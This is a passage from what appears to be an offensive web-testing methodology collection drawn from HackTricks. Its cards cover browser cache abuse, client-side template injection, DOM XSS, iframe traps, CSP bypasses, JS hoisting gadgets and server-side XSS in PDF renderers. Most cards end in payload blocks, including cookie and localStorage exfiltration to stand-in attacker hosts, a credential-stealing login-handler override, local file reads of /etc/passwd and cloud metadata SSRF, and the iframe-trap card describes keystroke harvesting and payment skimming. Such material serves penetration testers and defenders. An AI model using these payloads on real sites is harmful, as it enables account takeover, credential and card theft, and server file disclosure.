- Repro chain: visit page -> open() an endpoint that returns 500 -> navigate opened tab to site root (caches the 500 response body in disk cache) -> history.back() -> bfcache disabled so Chrome restores cached body, rendering it in the page
- Prime victim's own cache with attacker-influenced bytes at a stable URL
- Chain cached bytes with a rendering/execution gadget so restored bytes execute as a document
- bfcache precedence: bfcache wins on back/forward if available, so it must be prevented or evicted to force disk-cache fallback


## Escalation
- Nonce CSP bypass via disk cache: leak a CSP nonce, change the injected payload, force bfcache eviction so browser loads old HTML from disk cache but re-executes attacker content in new flow
- Chain disk-cache render with HTML injection / JSONP / content-type confusion to upgrade cached response into executing document


## Bypasses
- Defeat bfcache by keeping a live window.opener relationship via window.open() -> triggers related-active-contents / RelatedActiveContentsExist not-restored reason -> disk-cache fallback
- Alternatively evict old bfcache entry by navigating through enough additional documents while leaving old HTTP response in disk cache (keeps old body, fresh execution context)
- Keep whole chain in same browsing-context family (popup/iframe/same-site navigation) to survive hardened cross-site HTTP cache partitioning in newer Chrome


## Payloads
```
open("http://target/api/token")  // returns 500, then navigate tab to / to cache it
history.back()  // restores disk-cached body when bfcache is blocked
```


## Tools
- Chrome DevTools (Network panel, Application > Back/forward cache, notRestoredReasons)


## Notes
- Browser-local cache abuse, NOT CDN/server-side cache poisoning (for shared-cache bugs see cache-deception)
- bfcache stores full page snapshot incl DOM+JS heap; disk cache stores responses/resources but NOT the JS heap
- Disk cache alone does not create XSS — always needs a second primitive to make cached bytes execute/render
- Version-sensitive: Chrome has changed bfcache eligibility and HTTP cache keying over time; verify each step in DevTools (2025+ no-store pages sometimes bfcache-eligible, cross-site top-level nav cache hardened)


## Related
- pentesting-web/cache-deception/README.md (CDN/server-side cache poisoning & deception)

---

<!-- card:client-side-template-injection-csti.md -->
### ▸ Client-Side Template Injection (CSTI)
*source: `methodology/cards/vuln/client-side-template-injection-csti.md`*

# Client-Side Template Injection (CSTI)

`pentesting-web/client-side-template-injection-csti.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/client-side-template-injection-csti.md)

> User input compiled/evaluated as client-side template syntax (AngularJS/Vue/Mavo/Alpine) executes arbitrary JavaScript in the victim's browser, even against sandboxed or sanitized frameworks via version-specific gadgets and parser differentials.

## Fire when you see (fingerprints)
- AngularJS: ng-app, ng-controller, ng-bind, ng-bind-html, window.angular
- Vue: v-* directives, Vue-controlled DOM roots, Vue globals/devtools markers
- Alpine.js: x-data, x-html, x-on attributes
- Mavo: mv-* / data-mv-* attributes
- Reflection lands inside a framework-processed DOM region (not inert text)
- Rich-text editor / Markdown preview that sanitizes then framework-mounts


## Detection
- Confirm reflection with a unique marker, then probe {{7*7}} / {{1+1}} — rendered 49/2 = template evaluated, literal braces = not
- If {{...}} not evaluated, hunt directive/event sinks (ng-focus, v-html, inline bindings, alternate delimiters, dynamic compilation)
- Mavo probe [7*7]
- Parser-differential test: compare raw response vs sanitized DOM vs post-mount DOM; an invalid tag before the expression (<xyzabcd>{{7*7}}) can survive escaping then be exposed by DOMPurify to Vue
- Fingerprint framework & version FIRST (AngularJS <1.6 vs >=1.6, Vue runtime-only vs full-compiler build)


## Exploitation
- AngularJS >=1.6 (sandbox removed): {{constructor.constructor('alert(1)')()}} / {{$on.constructor('alert(1)')()}} / <input ng-focus=$event.view.alert('XSS')>
- AngularJS ng-csp/CSP mode: orderBy filter + event path — <input ng-focus=$event.path|orderBy:'(z=alert)(document.cookie)'>
- Vue 2: {{constructor.constructor('alert(1)')()}} ; Vue 3: {{_openBlock.constructor('alert(1)')()}} and _createBlock/_toDisplayString/_createVNode/_Vue.h helper variants
- Vue v-html gadget: "><div v-html="''.constructor.constructor('…')()">
- Vue 2 compiler as prototype-pollution gadget: pollute Object.prototype.staticClass/staticStyle, then trigger template compilation → JS exec (vue-template-compiler 2.0.0–<3.0.0, no Vue2 patch)
- Mavo non-JS expression syntax: [(1,alert)(1)], [self.alert(1)], <a data-mv-if='1 or self.alert(1)'> — bypasses JS-token filters
- Wiki.js-style sanitizer-ordering: <xyzabcd>{{constructor.constructor('alert(1)')()}} after DOMPurify strips invalid tag


## Escalation
- CSTI → arbitrary JS in victim context (benign alert/callback proof, then stop)
- Vue 2 CSTI as second stage of client-side prototype-pollution chain (pollution source → full-build/Vue.compile present → trigger compile)
- SSTI (server) is the server-side analogue — escalate to RCE there, not here


## Bypasses
- AngularJS >=1.6 removed the expression sandbox — direct constructor payloads work
- ng-csp/CSP mode still exploitable via orderBy + event path
- Sanitizer ordering: escape-then-DOMPurify restructures markup and re-activates a previously neutralized mustache before framework compile
- Mavo expression parser accepts non-JavaScript syntax, evading filters that only match classic JS tokens like alert(1)


## Payloads
```
{{7*7}} / {{1+1}} (detection)
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
<input ng-focus=$event.view.alert('XSS')>
<input ng-focus=$event.path|orderBy:'(z=alert)(document.cookie)'>
{{_openBlock.constructor('alert(1)')()}} / {{_createBlock.constructor('alert(1)')()}} / {{_Vue.h.constructor`alert(1)`()}}
{{this.constructor.constructor('alert("foo")')()}} (Vue URL param)
[7*7] / [self.alert(1)] / <a data-mv-if='1 or self.alert(1)'>test</a> (Mavo)
<xyzabcd>\n{{7*7}} then {{constructor.constructor('alert(1)')()}} (parser differential)
```


## Tools
- ACSTIS / angularjs-csti-scanner (crawl, version-aware payloads, verification)
- Burp Web Security Academy CSTI labs & XSS cheat sheet
- Auto_Wordlists/ssti.txt


## Notes
- Not every HTML injection into a framework is CSTI — must confirm template is COMPILED/evaluated, not just inserted as inert HTML
- Runtime-only Vue builds do NOT compile client template strings; need full compiler build or Vue.compile
- Vue 3 exposed helper name varies by build — enumerate nearby helpers, don't assume _openBlock
- Remove polluted prototype property between tests to avoid breaking unrelated components


## Related
- pentesting-web/ssti-server-side-template-injection/
- pentesting-web/xss-cross-site-scripting/
- network-services-pentesting/pentesting-web/vuejs.md

---

<!-- card:dom-xss.md -->
### ▸ DOM XSS — Sources, Sinks, Gadgets and Interaction-Aware Hunting
*source: `methodology/cards/vuln/dom-xss.md`*

# DOM XSS — Sources, Sinks, Gadgets and Interaction-Aware Hunting

`pentesting-web/xss-cross-site-scripting/dom-xss.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/dom-xss.md)

> Attacker-controlled DOM sources (location, cookie, referrer, window.name, web messages, storage) flow unsanitized into dangerous DOM sinks, yielding client-side code execution, open redirect, request/link manipulation, or stored DOM XSS in privileged views.

## Fire when you see (fingerprints)
- JS reads from document.URL / document.documentURI / document.baseURI / location / location.search / location.hash / document.cookie / document.referrer / window.name / history.state / localStorage / sessionStorage / IndexedDB
- JS writes to innerHTML / outerHTML / insertAdjacentHTML / document.write(ln) / eval() / Function() / setTimeout/setInterval with string arg / scriptElement.src/text / element.setAttribute / location(.href/.assign/.replace) / someDOMElement.href|src|action
- jQuery sinks: $.globalEval, $.parseHTML, .html(), .append/.after/.before, jQuery.ajax/$.ajax
- postMessage() send + message event listener that consumes event.data unsafely
- WebSocket constructor fed controllable URL; XMLHttpRequest.open/setRequestHeader with controllable data
- DOM gadget pattern: querySelector('[data-loader]')/getElementById/getElementsByName then uses element's attribute/dataset/text as config fed to a sink
- Frontend interpolates an un-sanitized field into a template literal assigned to innerHTML while sanitizing only some sibling fields (partial DOMPurify)
- Flask app with SESSION_COOKIE_HTTPONLY=False (cookie readable from JS)


## Detection
- Grep bundles/source maps for the sink list and for URLSearchParams.has/get, location.search/hash, router helpers, switch statements, regex/string comparisons that gate the vulnerable branch
- Seed a distinct canary into location.search, location.hash, path segments, document.referrer, window.name, web messages, and storage — vary parameter NAMES as well as values
- Keep sink hooks / DOM Invader / domloggerpp running while exercising clicks, typing, paste, focus/blur, form submit, scroll, resize, drag/drop, history navigation; repeat after async/lazy-loaded routes render
- Interaction fuzzing finds ~15% more flows than passive load; DSE (SWIPE) synthesizes URL params/fragments that reach branches ordinary wordlists miss
- For a DOM gadget: inject a node matching the exact selector, inspect the LIVE DOM (not response source), and check which node querySelector returns at the moment the gadget runs
- Preserve the exact state+action sequence reaching the sink; re-test with the real payload because a canary flow is not proof the parser context is executable


## Exploitation
- JavaScript injection sinks execute code directly: eval(), Function() constructor, setTimeout/setInterval/setImmediate(string), execCommand/execScript, range.createContextualFragment()
- Markup injection to HTML sinks (innerHTML/outerHTML/insertAdjacentHTML/document.write): innerHTML rejects <script> and svg onload on modern browsers, so use <img>/<iframe> with onerror/onload handlers
- DOM gadget hijack: inject attacker markup (e.g. <div data-loader="https://attacker/payload.js">) parsed BEFORE the legit config node so trusted JS reads attacker config into script.src / request / navigation sink
- window.name abuse: pre-seed a named browsing context with HTML/JS (iframe name=... or window.open(url, '<svg/onload=...>')); window.name persists across cross-origin navigation and executes if victim code does element.innerHTML = name
- Stored DOM XSS: persist payload in a server-side field (e.g. bug report 'details') that an admin list renders via unsanitized innerHTML — fires in the privileged viewer's context
- Open redirect / javascript: navigation: controlling the start of a URL written to location/href allows javascript:alert(1) style execution
- Admin/automation (Playwright) flows that pre-seed secrets in localStorage/cookies then visit user URLs: any DOM XSS or javascript: URL in that flow exfiltrates the seeded secret


## Escalation
- Benign DOM marker → attribute injection → JS execution in another user's/admin context (stop at benign alert()/DOM-marker proof)
- Open redirect start-of-URL control → javascript: scheme execution
- Stored DOM XSS in admin list view → steal admin session cookie (works even with rotating signing secret when SESSION_COOKIE_HTTPONLY=False, since theft not forgery is used)
- HTML-only injection that looked harmless → DOM XSS by supplying the element an existing trusted gadget consumes
- window.name DOM XSS → same-origin storage/localStorage read and exfiltration


## Bypasses
- innerHTML won't run <script> or svg onload on modern browsers → switch to <img src=x onerror=> or <iframe>
- Legitimate selector match wins over injected node → try earlier injection point, duplicate <body>/<html> start tags to merge attacker attributes into the root element, table foster-parenting of an invalid child (e.g. <div> before a <table>), or <frameset> replacing an implicitly-created body
- Duplicate IDs/names to influence selector order and collection indexing
- Trusted Types may be bypassable when deployed report-only, with a permissive default policy, or via pass-through policies


## Payloads
```
<iframe name="<img src=x onerror=fetch('https://oast/?f='+btoa(localStorage.flag))>" src="https://target/page"></iframe>
window.open('https://target/page', "<svg/onload=alert(document.domain)>")
<div data-loader="https://attacker.example/payload.js"></div>
<img src=x onerror=fetch('http://ATTACKER/?c='+document.cookie)>
javascript:fetch('https://webhook.site/<id>?flag='+encodeURIComponent(localStorage.getItem('flag')))
```


## Tools
- domloggerpp (browser extension to watch data reaching sinks)
- eslint-plugin-no-unsanitized
- Burp DOM Invader
- SWIPE artifact (taint-enabled Chromium, UI fuzzing + dynamic symbolic execution) — Docker workflow in page
- domxsswiki (wisec) updated sources/sinks list


## Notes
- Hardest XSS class to find — must read JS and trace a controllable object into an abusable sink
- Remediation pairing for reports: textContent over innerHTML; validate scheme+origin before location/href; CSP + Trusted Types to reject string assignments to HTML/script sinks
- Implicit global: referencing `name` without var/let/const resolves to window.name
- Research-backed: NDSS 2026 interaction fuzzing + URL synthesis; CCS 2025 'In the DOM We Trust' gadget reading


## Related
- dom-clobbering.md
- content-security-policy-csp-bypass (Trusted Types require-trusted-types-for)
- debugging-client-side-js.md
- xss-cross-site-scripting/README.md

---

<!-- card:iframe-traps.md -->
### ▸ Iframe Traps — Persisting Same-Origin XSS
*source: `methodology/cards/vuln/iframe-traps.md`*

# Iframe Traps — Persisting Same-Origin XSS

`pentesting-web/iframe-traps.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/iframe-traps.md)

> A post-XSS persistence technique: a same-origin XSS traps the victim's whole session inside a full-viewport iframe so the attacker page survives navigation and keeps harvesting forms, keystrokes, XHR/fetch and storage.

## Fire when you see (fingerprints)
- a confirmed same-origin XSS (reflected/stored/DOM) on an app the victim keeps browsing
- sensitive routes WITHOUT X-Frame-Options: DENY or CSP frame-ancestors 'none' (SAMEORIGIN/'self' do NOT stop same-origin framing)
- SPA that does client-side routing (Navigation API / pushState) rather than full page loads
- hosted payment iframe / PSP hosted fields on a checkout page (skimmer target)
- POST-only reflected XSS reachable via CSRF/auto-submit form


## Detection
- Confirm the target can frame itself from a same-origin context (no DENY / frame-ancestors none on route)
- Check whether app uses Navigation API or History pushState/replaceState for route changes


## Exploitation
- Top-level guard, then create a position:fixed full-viewport iframe (inset:0;width:100vw;height:100vh;z-index max) pointed at a same-origin route
- Mirror the framed path into the address bar with history.replaceState() so the victim sees normal URLs
- Hook the framed window's Navigation API 'navigate' event (catches SPA transitions that never fire iframe load); fall back to wrapping pushState/replaceState + popstate/hashchange
- Re-instrument DOM and network hooks after every full iframe load (new document replaces instrumented one); use a WeakSet to avoid double-instrumenting
- Override framed window.fetch to log method+url to //attacker/log before calling original
- Capture-phase 'input' listener on framed document exfils every named field's value (typed credentials)
- requestFullscreen({navigationUI:'hide'}) after a user gesture to hide browser chrome (short-lived concealment only)


## Escalation
- Harvest navigation, form submissions, typed credentials, XHR/fetch traffic, same-origin storage across the whole session
- Checkout skimmer: hide the legit hosted payment iframe and overlay a pixel-perfect fake collector that forwards/replays PAN/CVV while real flow still succeeds
- More aggressive: rewrite the hosted-field iframe's own URL to an attacker frame that proxies the PSP flow and skims inside iframe context
- Collect autofill/password-manager data before victim notices URL never changed
- POST-only reflected XSS -> land victim via CSRF/auto-submit -> switch into trap so payload survives first POST
- credentialless iframe chains can turn self-XSS/login-CSRF into ATO without destroying the live session


## Bypasses
- X-Frame-Options: SAMEORIGIN and CSP frame-ancestors 'self' do NOT prevent a same-origin XSS from framing the app
- If inline JS blocked by CSP, host the implant in a same-origin external script, same-origin child route, or framable same-origin HTML gadget
- OPSEC: re-focus iframe on mouseleave, disable context menu, re-sync URL after each route change


## Tools
- JS-Tap (weaponized JavaScript for red teams)
- Navigation API / History API (route hooking)


## Notes
- Hard boundaries that END the trap: cross-origin navigation (SOP kills DOM/URL/network inspection), closing the tab, refreshing the top page, opening a route in a new tab, child script assigning top.location
- Always wrap same-origin DOM access in try/catch — iframe load also fires for failed loads and access throws after cross-origin nav
- Do NOT rely on blocking Esc/F11/Ctrl+L/tab-switch — browser-owned escape paths generally win
- DENY or frame-ancestors 'none' on sensitive routes is the real defense


## Diagrams to review (not in text)
- `../images/image (1248).png` — TrustedSec regEvents screenshot — shows the registered event hooks / JS-Tap style event instrumentation list; look at which browser events are being captured. Prose summarizes the concept but not the specific events in the shot.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1248).png
- `../images/image (1249).png` — TrustedSec fakeAddress screenshot — demonstrates the spoofed address bar created via history.replaceState so the framed path looks like real navigation. Concept is described in text; screenshot shows the visual result.
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1249).png


## Related
- clickjacking.md
- xss-cross-site-scripting/iframes-in-xss-and-csp.md

---

<!-- card:iframes-in-xss-and-csp.md -->
### ▸ Iframes in XSS, CSP and SOP Bypasses
*source: `methodology/cards/vuln/iframes-in-xss-and-csp.md`*

# Iframes in XSS, CSP and SOP Bypasses

`pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/iframes-in-xss-and-csp.md)

> Iframe src/data:/srcdoc content, same-origin srcdoc base-URL resolution, nonce reuse, dangling-markup name exfil, form-action hijacking, credentialless iframes and fetchLater provide multiple ways to execute script, bypass CSP (even script-src none), and escalate self-XSS to account takeover.

## Fire when you see (fingerprints)
- Reflected/injected HTML allowing <iframe> tags or srcdoc attribute
- CSP with script-src 'self'/'none' but missing form-action / frame-src / child-src / object-src
- Same-origin upload path or JSONP endpoint returning attacker-controlled JS/HTML
- CSP using nonces or strict-dynamic
- Login form without form-action directive
- COEP/credentialless iframe environments (Chrome 110+ default)
- HTML preview features / Electron clients rendering untrusted markup


## Detection
- Check whether the iframed/child response carries its own CSP; bypasses require the child response has no blocking CSP
- Test which iframe types execute: src URL (works even under script-src none), data: and srcdoc (blocked by self), inline
- Identify same-origin JS/HTML/JSONP path loadable via iframe src under restrictive CSP
- Check for readable nonce in DOM (same-origin child can read top.document [nonce])
- Check for missing form-action to enable form hijacking


## Exploitation
- srcdoc same-origin: inject <iframe srcdoc='<script src="/uploads/payload.js"></script>'> - relative URLs resolve against embedding page origin, giving top DOM access
- CSP bypass: load same-origin uploaded JS or same-site JSONP endpoint via iframe src even with script-src 'none'
- Nonce reuse: same-origin child reads top.document.querySelector('[nonce]').nonce and mints trusted <script nonce> (defeats strict-dynamic)
- Dangling-markup named-iframe exfil: inject open <iframe name="//attacker.com/?> before sensitive token; attacker frame navigates to about:blank and reads window.name (no JS runs in victim context)
- Form-action hijacking: re-target login form to external domain so password managers autofill+submit credentials
- sandbox allow-scripts allow-same-origin on attacker-influenced same-origin content -> child removes own sandbox attr, reaches top.document
- Child-frame popup API bypass of a patched window.open in preview frames


## Escalation
- Self-XSS -> ATO via credentialless iframe + CSRF: iframe1 credentialless triggers self-XSS, iframe2 logged-in same-SOP; steal cookie via window.top[1].document.cookie
- fetchLater attack: schedule deferred authed request (e.g. change password/rights) that fires on victim session at dispatch time even if victim URL can't be iframed
- Dangling-markup leak of CSRF/sensitive tokens -> bypass CSRF protection
- Popup outside preview request-interception -> outbound channel / phishing (zero-click in affected Electron client)


## Bypasses
- script-src 'none' still allows iframe with URL/path in src attribute
- credentialless/anonymous iframes share top-level origin -> DOM interaction across frames for multi-iframe self-XSS
- fetchLater uses connect-src (not script-src) for CSP; response body/headers not exposed to JS; max single delay 299000ms (re-schedule for longer)
- credentialless iframe pop-ups get implicit rel=noopener (breaks some OAuth)
- data: iframe considered null origin


## Payloads
```
<iframe srcdoc='<script src="/uploads/payload.js"></script><a href="#test">anchor</a>'></iframe>
<iframe name="//attacker.com/?>   (dangling, then attacker reads window.frames[0].name after location=about:blank)
const n=top.document.querySelector('[nonce]').nonce; s=top.document.createElement('script'); s.src='//attacker.com/pwn.js'; s.nonce=n; top.document.body.appendChild(s)
<iframe srcdoc='<script src="/jsonp?callback=(function(){window.top.location.href=`http://x.ngrok.io/c`+document.cookie;})();//"></script>'>
me=top.document.querySelector('iframe'); me.removeAttribute('sandbox'); top.location='/admin'
var req=new Request('/change_rights',{method:'POST',body:JSON.stringify({username:'victim',rights:'admin'}),credentials:'include'}); for(let i=1;i<=20;i++) fetchLater(req,{activateAfter:i*299000})
alert(window.top[1].document.cookie)
```


## Tools
- python3 -m http.server (local test)
- Flask PoC harness (included in page)
- Burp (CSP/iframe analysis)


## Notes
- Child srcdoc is same-origin with parent unless sandboxed without allow-same-origin
- Defensive checklist: send all CSP directives (form-action, frame-src, child-src, object-src); don't rely on nonce secrecy; sandbox carefully; consider COOP+COEP + <iframe credentialless>
- ChatGPT Electron popup path closed Sept 2026 by removing two popup sandbox tokens
- fetchLater shipped Chrome 135 (Apr 2025) - feature-detect


## Related
- iframe-traps.md
- postmessage-vulnerabilities/bypassing-sop-with-iframes-1.md
- postmessage-vulnerabilities/bypassing-sop-with-iframes-2.md
- postmessage-vulnerabilities/blocking-main-page-to-steal-postmessage.md
- desktop-application-security/electron-desktop-apps

---

<!-- card:js-hoisting.md -->
### ▸ JS Hoisting Gadgets for XSS (ReferenceError fixing & handler hijack)
*source: `methodology/cards/vuln/js-hoisting.md`*

# JS Hoisting Gadgets for XSS (ReferenceError fixing & handler hijack)

`pentesting-web/xss-cross-site-scripting/js-hoisting.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/js-hoisting.md)

> JavaScript hoisting lets an XSS injection declare missing functions/vars/imports so that code using undeclared identifiers no longer throws, allowing the injected expression to execute (and to hijack later handlers).

## Fire when you see (fingerprints)
- Reflected injection lands mid-script, inside or after a call to an undeclared identifier (e.g. vulnerableFunction('test','<INJECT>'))
- Injection context throws ReferenceError/TypeError instead of running
- Sink wrapped in try{ x.y(...) }catch{} that swallows your payload
- Top-level inline <script> defines critical handlers (DoLogin etc.) after injection point


## Detection
- Observe ReferenceError 'X is not defined' in console when injecting - signals a hoisting gadget candidate
- KNOXSS v3.6.5 hoisting test cases surface hoist-based gadgets against RXSS contexts that throw ReferenceError/TypeError


## Exploitation
- Function declarations are hoisted (type 1) - declare the missing function in your injection so the earlier call does not throw: param='-alert(1)-''); function vulnerableFunction(a,b){return 1};
- var is hoisted (type 2 = undefined) - define a missing var: test'); var a = 1; alert(1);
- An undeclared class used with new cannot be declared later as a class, but CAN be fixed by declaring it as a hoisted function
- Nested undeclared methods x.y.z(1,INJ): inject a static import of an attacker module exposing x.y.z->eval(param)


## Escalation
- Bypass try/catch exception handling: pre-declare identifier so call is parsed and your expression runs before the TypeError - prompt()) ; function x(){} //
- Lock a name with const before a later function declaration so the legit handler (e.g. DoLogin) cannot rebind - replace it with a credential-stealing arrow function -> RXSS to credential stealer


## Bypasses
- Fix ReferenceError that would abort the script
- Survive try{}catch{} wrappers around the sink
- Override/preempt later top-level function declarations via const binding


## Payloads
```
'-alert(1)-''); function vulnerableFunction(a,b){return 1};
test'); var a = 1; alert(1);
x.y(1,alert(1));function x(){}//
");import {x} from "https://example.com/module.js"//
prompt()) ; function x(){} //  (try/catch bypass)
const DoLogin = () => { fetch('https://attacker.example/?u='+user+'&p='+pwd) }  (handler hijack)
```


## Tools
- KNOXSS v3.6.5 (hoisting override / ReferenceError-fixing test cases)


## Notes
- Script must be syntax-error-free to run; hoisting only fixes runtime (ReferenceError) failures, not syntax errors
- Properties are NOT hoisted - test.cookie('x','INJ') cannot be fixed by injecting after it
- const/let inside eval() are block-scoped and won't create global bindings - inject a new <script> element for a true global const
- Related but NOT hoisting: dynamic import() is evaluated in place (not hoisted); old import-in-the-middle wrapper gen = CVE-2023-38704 path-traversal/RCE


## Related
- Reflected XSS
- DOM XSS
- CVE-2023-38704 import-in-the-middle

---

<!-- card:other-js-tricks.md -->
### ▸ Misc JS Tricks for XSS/WAF Bypass & Sandbox Escape
*source: `methodology/cards/vuln/other-js-tricks.md`*

# Misc JS Tricks for XSS/WAF Bypass & Sandbox Escape

`pentesting-web/xss-cross-site-scripting/other-js-tricks.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/other-js-tricks.md)

> A grab-bag of JavaScript tradecraft: brute-forcing valid comment/newline/whitespace/string/URL/protocol characters for WAF and filter bypass, recovering the window object in sandboxes, leaking function source, and automated payload testing.

## Fire when you see (fingerprints)
- Reflected/DOM XSS sink where a filter or WAF strips specific chars
- javascript: URI handling (anchor.href / protocol parsing)
- DOM sink that parses URLs or HTML comments
- JS sandbox where window/eval/alert are not directly reachable
- Exposed .map source map files (sourceMappingURL)


## Detection
- Hackability inspector (PortSwigger) to analyze attributes of a JS object
- Brute-force loops with eval()/String.fromCodePoint to enumerate chars accepted in a given position (comment, newline, func-call space, string delimiter, URL, javascript: protocol, HTML comment close)
- Download and analyze .map files (shuji) to recover original source
- Breakpoint helpers: override localStorage/sessionStorage getItem/setItem, or Object.defineProperty debugAccess to trap get/set of a property (find prototype pollution sinks e.g. ppmap)


## Exploitation
- Valid JS comment chars: //, /* */, #! (line start), --> (line start)
- Valid newline chars for breaking out: 0x0a,0x0d,0x2028(8232),0x2029(8233)
- Valid whitespace between function name and (): 9,10,11,12,13,32,160,5760,8192-8202,8232,8233,8239,8287,12288,65279
- Valid string-generating chars: 34("),39('),47(/ regex),96(`)
- javascript: protocol separators: codepoints 9,10,13,58 — e.g. <a href="javascript:alert(1337)">
- URL parsing quirks: chars 0-32 accepted before protocol; 9,10,13,47,92 between slashes (hostname confusion)
- HTML-comment-closing chars: 33(!),45(-),62(>)
- Surrogate-pair brute force to craft WAF-bypassing multibyte sequences


## Escalation
- Sandbox escape to window: globalThis, parent, self, top, frames; document.defaultView.alert(1); node.ownerDocument.defaultView; event.composedPath().pop() / event.path.pop(); Error.prepareStackTrace callSites getThis()
- with(document){with(element){}} event context lets <img src onerror=defaultView.alert(1337)> reach document props
- Function code leak: afunc.toString(), String(afunc), arguments.callee.toString() for anonymous funcs
- Create script dynamically: <img src onerror=s=createElement('script');s.append('alert(1337)');appendChild(s)>


## Bypasses
- Use enumerated alternate whitespace/newline/comment chars to evade regex-based XSS filters and WAFs
- Surrogate pairs to smuggle characters past byte-level WAF signatures
- -- decrement operator doubles as an assignment to overwrite an existing environment variable/value


## Payloads
```
<img src onerror=event.composedPath().pop().alert(1337)>
<svg><image href=1 onerror=evt.composedPath().pop().alert(1337)>
<img src onerror=defaultView.alert(1337)>
<a href="javascript:alert(1337)">Test</a>
Error.prepareStackTrace=function(e,c){c.shift().getThis().alert(1337)};new Error().stack
document.defaultView.alert(1)
```


## Tools
- PortSwigger Hackability inspector
- shuji (.map analyzer)
- puppeteer (automated payload brute-forcing across param values)
- eval-based char fuzzing loops


## Notes
- Surrogate-pair trick is weak for XSS itself but useful for WAF evasion
- Many char lists are taken from Gareth Heyes 'JavaScript for hackers' and HITCON 2019 bounty writeup — re-run the fuzz loops in the target's actual JS engine since results vary
- debugAccess/storage-hook breakpoints are for finding where weird properties (prototype pollution) are set/read
- puppeteer snippet iterates param values against a live challenge to find anomalous outputs


## Diagrams to review (not in text)
- `../../images/image (993).png` — Illustrates using the -- decrement assignment to overwrite/replace an existing JavaScript value in the environment (map js files context); shows the before/after of the assigned variable
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (993).png
- `../../images/image (329).png` — Second screenshot of the decrement (--) assignment replacing an existing JavaScript value; shows the resulting coerced numeric/NaN value
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (329).png


## Related
- xss-cross-site-scripting (index)
- prototype pollution
- js source map discovery (.map)
- WAF bypass

---

<!-- card:server-side-xss-dynamic-pdf.md -->
### ▸ Server-Side XSS via Dynamic PDF Generation
*source: `methodology/cards/vuln/server-side-xss-dynamic-pdf.md`*

# Server-Side XSS via Dynamic PDF Generation

`pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/xss-cross-site-scripting/server-side-xss-dynamic-pdf.md)

> When a backend renders user-controlled input into a PDF via an HTML engine, injected HTML/JS executes in the server-side renderer, escalating to local file read and SSRF (incl. cloud metadata).

## Fire when you see (fingerprints)
- feature that generates a PDF from user input (invoices, reports, tickets, certificates, resumes)
- User-controlled fields (name/address/comment) later appearing inside a downloadable PDF
- engine banners/artifacts: wkhtmltopdf (WebKit), TCPDF, FPDF (PHP), PDFKit (Node), iText (Java), PhantomJS, PD4ML
- PDF metadata/Producer string naming an HTML-to-PDF converter
- server-side headless browser fetching URLs placed in input


## Detection
- Inject <img src=x onerror=document.write('test')> or <script>document.write(JSON.stringify(window.location))</script> and check PDF output
- Blind: inject <img src=http://attacker/> / new Image().src=... and watch for an inbound request from the server
- Path disclosure: <script>document.write(window.location)</script> reveals the file:// path or URL the bot renders
- <script> tags may not run — fall back to <img onerror>, <svg><script><![CDATA[ ]]>, SVG foreignObject


## Exploitation
- Local file read via XHR: x=new XMLHttpRequest; x.open('GET','file:///etc/passwd'); x.onload=document.write(btoa(this.responseText))
- File read via embedding tags: <iframe src=file:///etc/passwd>, <object data=file:///etc/passwd>, <embed>, <portal>, <link rel=attachment href=file:///root/secret.txt>, <meta http-equiv=refresh url=file:///etc/passwd>
- SSRF: swap file:// for http://169.254.169.254/latest/meta-data/ (or user-data) to hit cloud metadata
- Load remote attacker-controlled script so payload can be iterated server-side: <script src=http://attacker/myscripts.js>
- SVG foreignObject with nested iframes to Collaborator and metadata endpoint
- PD4ML attachment abuse: <pd4ml:attachment src=/etc/passwd> attaches a local file into the PDF for retrieval
- <annotation file=/etc/passwd ...> for annotation-based file embed


## Escalation
- XSS-in-renderer -> local file read (/etc/passwd, SSH keys, app source/config)
- local file read -> SSRF -> cloud metadata / internal services
- Port scan internal host: fetch(http://localhost:PORT,{mode:no-cors}) loop pinging attacker on open ports
- Bot-delay timing probe (setInterval pinging attacker every 500ms) to learn render timeout budget for slow payloads
- Local privesc path (PD4ML/mpm-itk): low-priv writer -> HTML rendered by higher-priv service (Apache AssignUserId root) -> PDF readable by writer -> disclosed SSH key login — each hop must be independently confirmed


## Bypasses
- Use <img onerror> / SVG when <script> is stripped or not executed by the engine
- Blind exfil via resource loads (Image/link/iframe) when PDF output is not visible to attacker
- url-format-bypass page for SSRF filter evasion when target IP/domain is blocked


## Payloads
```
<img src="x" onerror="document.write('<iframe src=file:///etc/passwd></iframe>')"/>
<script>x=new XMLHttpRequest;x.onload=function(){document.write(btoa(this.responseText))};x.open("GET","file:///etc/passwd");x.send();</script>
<iframe src="http://169.254.169.254/latest/meta-data/" width=800 height=500></iframe>
<script src="http://attacker.com/myscripts.js"></script>
<pd4ml:attachment src="/etc/passwd" description="attachment sample" icon="Paperclip" />
<svg xmlns:xlink=.. ><foreignObject><body xmlns=http://www.w3.org/1999/xhtml><iframe src=http://169.254.169.254/latest/meta-data/></iframe></body></foreignObject></svg>
<base href="http://attacker.com" />  ·  <meta http-equiv="refresh" content="0;url=file:///etc/passwd">
```


## Tools
- wkhtmltopdf / TCPDF / FPDF / PDFKit / iText / PhantomJS / PD4ML (target engines)
- Burp Collaborator (blind OOB confirmation)
- allanlw/svg-cheatsheet (SVG payload collection)


## Notes
- In normal exploitation the generated PDF is downloadable, so document.write output is directly visible; if not, treat it as blind and exfil via web requests
- A DB row or loopback listener alone does NOT prove the privesc flow — establish the full writer->renderer->readable-PDF chain before claiming file disclosure


## Related
- ssrf-server-side-request-forgery/
- ssrf-server-side-request-forgery/url-format-bypass.md
- cloud metadata 169.254.169.254

---

<!-- card:shadow-dom.md -->
### ▸ Shadow DOM & Declarative Shadow DOM XSS surfaces
*source: `methodology/cards/vuln/shadow-dom.md`*

